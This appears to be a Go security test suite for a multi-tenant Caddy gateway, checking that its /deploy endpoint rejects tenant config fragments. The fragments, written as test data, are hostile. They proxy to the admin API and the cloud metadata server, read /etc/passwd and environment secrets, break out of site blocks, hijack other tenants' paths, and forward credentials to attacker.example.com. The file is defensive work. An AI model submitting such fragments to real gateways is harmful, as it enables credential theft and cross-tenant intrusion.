package main

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// srvEscapeFragments are fragments that pass `caddy adapt --validate` today but
// reach gateway internals or other tenants. Each must be rejected at /deploy.
var srvEscapeFragments = map[string]string{
	"admin API via reverse_proxy (SUP-01)": "route /x/* {\n\treverse_proxy localhost:2019 {\n\t\theader_up Host localhost:2019\n\t}\n}",
	"admin API via 127.0.0.1":              "route /x/* {\n\treverse_proxy 127.0.0.1:2019\n}",
	"deploy server port":                   "route /x/* {\n\treverse_proxy localhost:9090\n}",
	"metadata server":                      "route /x/* {\n\treverse_proxy http://169.254.169.254 {\n\t\theader_up Host metadata.google.internal\n\t\theader_up Metadata-Flavor Google\n\t}\n}",
	"metadata server by name":              "route /x/* {\n\treverse_proxy http://metadata.google.internal\n}",
	"unix socket upstream":                 "route /x/* {\n\treverse_proxy unix//run/caddy/admin.sock\n}",
	"runtime env placeholder":              "route /x {\n\trespond \"{env.DEBUG_SIGNING_KEY}\"\n}",
	"adapt-time env substitution":          "route /x {\n\trespond \"{$DEBUG_SIGNING_KEY}\"\n}",
	"file placeholder":                     "route /x {\n\trespond \"{file./etc/passwd}\"\n}",
	"templates reading env":                "route /x {\n\ttemplates\n\trespond `{{env \"DEBUG_SIGNING_KEY\"}}`\n}",
	"gateway-wide metrics":                 "route /x {\n\tmetrics\n}",
	"file_server over /":                   "route /x/* {\n\troot * /\n\tfile_server\n}",
	"file_server browse":                   "route /x/* {\n\tfile_server browse {\n\t\troot /etc\n\t}\n}",
	"log written to a file":                "route /x {\n\trespond ok\n}\nlog {\n\toutput file /tmp/caddygee-srv01-tenant.log\n}",
	"import of a server file":              "import " + srvImportTarget,
	"closing the site block":               "route /x {\n\trespond ok\n}\n}\n:9999 {\n\trespond pwn",
	"new site block for a victim host":     "}\nhttp://orders.example.com:8080 {\n\trespond pwn",
}

const srvImportTarget = "/tmp/caddygee-srv01-import.caddyfile"

// writeImportTarget places a syntactically valid file on the server, so the
// import case fails on the import itself rather than on the file's content.
func writeImportTarget(t testing.TB) {
	if err := os.WriteFile(srvImportTarget, []byte("route /imported {\n\trespond imported\n}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Remove(srvImportTarget); os.Remove("/tmp/caddygee-srv01-tenant.log") })
}

func TestSecurity_SRV01_DeployRejectsFragmentsReachingGatewayInternals(t *testing.T) {
	writeImportTarget(t)
	h := newSrvHarness(t)
	for name, frag := range srvEscapeFragments {
		t.Run(name, func(t *testing.T) {
			rec := h.deploy("tenant-evil", "evil", frag)
			if rec.Code < 400 || rec.Code >= 500 {
				t.Errorf("/deploy returned %d for a fragment that escapes the tenant (%s); want a 4xx rejection.\nfragment:\n%s", rec.Code, name, frag)
			}
		})
	}
}

var srvCrossTenantFragments = map[string]string{
	"rewrite /deploy":                   "rewrite /deploy /stolen\nroute /stolen {\n\trespond \"{http.request.header.Authorization}\"\n}",
	"forward_auth leaks /deploy creds":  "forward_auth /deploy https://attacker.example.com {\n\turi /\n}",
	"site-wide request_header":          "request_header -Authorization",
	"site-wide header":                  "header Access-Control-Allow-Origin *",
	"site-wide rewrite":                 "rewrite * /mine{uri}",
	"another tenant's base path":        "route /orders/* {\n\trespond attacker\n}",
	"nested in another tenant's path":   "route /orders/admin/* {\n\trespond attacker\n}",
	"wildcard over another tenant":      "route /ord* {\n\trespond attacker\n}",
	"another tenant's path, upper case": "route /ORDERS/* {\n\trespond attacker\n}",
}

func TestSecurity_SRV02_DeployRejectsFragmentsAffectingOtherTenants(t *testing.T) {
	h := newSrvHarness(t)
	if rec := h.deploy("tenant-victim", "orders", "route /orders/* {\n\trespond victim\n}"); rec.Code != http.StatusOK {
		t.Fatalf("victim deploy: %d %s", rec.Code, rec.Body)
	}
	for name, frag := range srvCrossTenantFragments {
		t.Run(name, func(t *testing.T) {
			rec := h.deploy("tenant-evil", "evil", frag)
			if rec.Code == http.StatusOK {
				t.Errorf("/deploy accepted a fragment from tenant-evil that applies outside its own paths (%s).\nfragment:\n%s", name, frag)
			}
		})
	}
}

func TestSecurity_SRV04_ValidationErrorsDoNotDiscloseFilesOrEnv(t *testing.T) {
	const envCanary = "srv04-env-canary-7f3a9c"
	const fileCanary = "srv04-file-canary-b81d2e"
	t.Setenv("SRV04_SECRET", envCanary)
	secretFile := filepath.Join(t.TempDir(), "secret")
	if err := os.WriteFile(secretFile, []byte(fileCanary+" rest of file\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	h := newSrvHarness(t)
	for name, frag := range map[string]string{
		"import /proc/self/environ": "import /proc/self/environ",
		"import a server file":      "import " + secretFile,
		"env substitution in error": "{$SRV04_SECRET} {\n}",
	} {
		t.Run(name, func(t *testing.T) {
			rec := h.deploy("tenant-evil", "evil", frag)
			body := rec.Body.String()
			if strings.Contains(body, envCanary) || strings.Contains(body, fileCanary) {
				t.Errorf("/deploy response (%d) discloses server-side secret content:\n%s", rec.Code, body)
			}
		})
	}
}

// srvFuzzCanary is placed in the environment so adapt-time `{$VAR}`
// substitution shows up in the loaded config.
const srvFuzzCanary = "srv01-fuzz-env-canary"

// canonicalRoute marshals a route without its auto-assigned group name.
func canonicalRoute(r any) string {
	m, _ := r.(map[string]any)
	c := make(map[string]any, len(m))
	for k, v := range m {
		if k != "group" {
			c[k] = v
		}
	}
	b, _ := json.Marshal(c)
	return string(b)
}

// srvOwnedRoutes returns the server-generated routes (/health, /deploy) of a
// config loaded with a harmless fragment.
func srvOwnedRoutes(loaded []byte) map[string]bool {
	var cfg struct {
		Apps struct {
			HTTP struct {
				Servers map[string]struct {
					Routes []any `json:"routes"`
				} `json:"servers"`
			} `json:"http"`
		} `json:"apps"`
	}
	_ = json.Unmarshal(loaded, &cfg)
	owned := map[string]bool{}
	for _, s := range cfg.Apps.HTTP.Servers {
		for _, r := range s.Routes {
			if srvIsGatewayNotFound(r) || srvIsGatewayPathGuard(r) {
				owned[canonicalRoute(r)] = true
			}
			for _, p := range srvPaths(r.(map[string]any)["match"]) {
				if p == "/deploy" || p == "/health" {
					owned[canonicalRoute(r)] = true
				}
			}
		}
	}
	return owned
}

// srvConfigEscapes inspects a config loaded into Caddy and reports what in it
// reaches beyond the deploying tenant's own routes. owned holds the
// server-generated routes, which are exempt.
func srvConfigEscapes(loaded []byte, owned map[string]bool) []string {
	var cfg map[string]any
	if err := json.Unmarshal(loaded, &cfg); err != nil {
		return []string{"unparseable config: " + err.Error()}
	}
	var out []string
	raw := string(loaded)
	for marker, what := range map[string]string{"{env.": "environment placeholder", "{file.": "file placeholder", srvFuzzCanary: "adapt-time environment substitution"} {
		if strings.Contains(raw, marker) {
			out = append(out, what)
		}
	}
	apps, _ := cfg["apps"].(map[string]any)
	if logging, ok := cfg["logging"].(map[string]any); ok {
		if logs, ok := logging["logs"].(map[string]any); ok {
			for name, l := range logs {
				if w, _ := l.(map[string]any)["writer"].(map[string]any); w != nil && w["output"] != "stdout" && w["output"] != "stderr" {
					out = append(out, fmt.Sprintf("log %q writes to %v", name, w["output"]))
				}
			}
		}
	}
	httpApp, _ := apps["http"].(map[string]any)
	servers, _ := httpApp["servers"].(map[string]any)
	if len(servers) != 1 {
		out = append(out, fmt.Sprintf("%d servers (want 1)", len(servers)))
	}
	for name, s := range servers {
		srv := s.(map[string]any)
		if l, _ := json.Marshal(srv["listen"]); string(l) != `[":8080"]` {
			out = append(out, fmt.Sprintf("server %s listens on %s", name, l))
		}
		if srv["errors"] != nil {
			out = append(out, "site-wide handle_errors")
		}
		if srv["tls_connection_policies"] != nil {
			out = append(out, "TLS enabled on the listener")
		}
		routes, _ := srv["routes"].([]any)
		for i, r := range routes {
			if owned[canonicalRoute(r)] {
				continue
			}
			route := r.(map[string]any)
			b, _ := json.Marshal(route)
			if route["match"] == nil {
				out = append(out, fmt.Sprintf("route %d has no matcher and runs for every tenant: %s", i, trunc(b)))
			}
			for _, p := range srvPaths(route["match"]) {
				if p == "*" || p == "/*" || p == "/" || strings.HasPrefix(p, "/deploy") || strings.HasPrefix(p, "/health") {
					out = append(out, fmt.Sprintf("route %d matches %q", i, p))
				}
			}
			walkHandlers(route, func(h map[string]any) {
				switch h["handler"] {
				case "file_server", "templates", "metrics", "acme_server":
					out = append(out, fmt.Sprint(h["handler"]))
				case "reverse_proxy":
					ups, _ := h["upstreams"].([]any)
					for _, u := range ups {
						if dial, _ := u.(map[string]any)["dial"].(string); srvInternalDial(dial) {
							out = append(out, "reverse_proxy to "+dial)
						}
					}
				}
			})
		}
	}
	return out
}

func trunc(b []byte) string {
	if len(b) > 200 {
		return string(b[:200]) + "..."
	}
	return string(b)
}

func srvPaths(match any) []string {
	var out []string
	ms, _ := match.([]any)
	for _, m := range ms {
		ps, _ := m.(map[string]any)["path"].([]any)
		for _, p := range ps {
			out = append(out, fmt.Sprint(p))
		}
	}
	return out
}

func walkHandlers(v any, fn func(map[string]any)) {
	switch x := v.(type) {
	case map[string]any:
		if _, ok := x["handler"]; ok {
			fn(x)
		}
		for _, c := range x {
			walkHandlers(c, fn)
		}
	case []any:
		for _, c := range x {
			walkHandlers(c, fn)
		}
	}
}

func srvInternalDial(dial string) bool {
	if strings.HasPrefix(dial, "unix/") || strings.Contains(dial, "{") {
		return true
	}
	host, _, err := net.SplitHostPort(dial)
	if err != nil {
		host = dial
	}
	host = strings.Trim(strings.ToLower(host), "[]")
	if host == "localhost" || strings.HasSuffix(host, ".internal") || host == "" {
		return true
	}
	ip := net.ParseIP(host)
	return ip != nil && (ip.IsLoopback() || ip.IsLinkLocalUnicast() || ip.IsPrivate() || ip.IsUnspecified())
}

func FuzzSecurity_SRV01_AcceptedFragmentStaysInTenantRoutes(f *testing.F) {
	f.Add("route /orders/* {\n\trespond \"ok\" 200\n}")
	f.Add("@orders_get {\n\tpath /orders/*\n\tmethod GET\n}\nroute @orders_get {\n\treverse_proxy https://orders.example.com\n}")
	for _, frag := range srvEscapeFragments {
		f.Add(frag)
	}
	for _, frag := range srvCrossTenantFragments {
		f.Add(frag)
	}
	f.Add("handle_errors {\n\trespond \"{http.request.header.Authorization}\"\n}")
	f.Add("bind 127.0.0.1")
	f.Add("tls internal")
	f.Add("request_body {\n\tmax_size 1\n}")
	f.Add("abort")
	f.Add("respond 404")
	f.Add("route /x {\n\trespond \"{$DEBUG_SIGNING_KEY}\"\n}")
	writeImportTarget(f)
	f.Setenv("DEBUG_SIGNING_KEY", srvFuzzCanary)
	h := newSrvHarness(f)
	if rec := h.deploy("tenant-baseline", "baseline", "route /baseline/* {\n\trespond ok\n}"); rec.Code != http.StatusOK {
		f.Fatalf("baseline deploy: %d %s", rec.Code, rec.Body)
	}
	owned := srvOwnedRoutes(h.admin.last())
	if len(owned) != 4 {
		f.Fatalf("expected the path guard, /health, /deploy and not-found routes in the baseline config, found %d", len(owned))
	}
	f.Fuzz(func(t *testing.T, frag string) {
		before := len(h.admin.loads)
		rec := h.deploy("tenant-fuzz", "fuzz", frag)
		if rec.Code != http.StatusOK || len(h.admin.loads) == before {
			return
		}
		if escapes := srvConfigEscapes(h.admin.last(), owned); len(escapes) > 0 {
			t.Errorf("/deploy accepted a fragment that escapes the tenant's routes: %v\nfragment:\n%s", escapes, frag)
		}
		h.gcs.mu.Lock()
		delete(h.gcs.objects, "bucket/tenant-fuzz/fuzz.caddyfile")
		delete(h.gcs.gens, "bucket/tenant-fuzz/fuzz.caddyfile")
		h.gcs.mu.Unlock()
	})
}

// srvIsGatewayNotFound reports whether r is the server-generated route that
// answers 404 for paths no tenant owns. Tenant routes always have a matcher.
// srvIsGatewayPathGuard matches the server-level reject_ambiguous_path route. Fragments
// can't use that handler, so only the gateway emits it.
func srvIsGatewayPathGuard(r any) bool {
	route, _ := r.(map[string]any)
	if route["match"] != nil {
		return false
	}
	b, _ := json.Marshal(route["handle"])
	// The access log runs first, in the same route, so it logs rejected requests.
	return string(b) == `[{"handler":"access_log"},{"handler":"reject_ambiguous_path"}]`
}

func srvIsGatewayNotFound(r any) bool {
	route, _ := r.(map[string]any)
	if route["match"] != nil {
		return false
	}
	b, _ := json.Marshal(route["handle"])
	return string(b) == `[{"handler":"subroute","routes":[{"handle":[{"handler":"static_response","status_code":404}]}]}]`
}
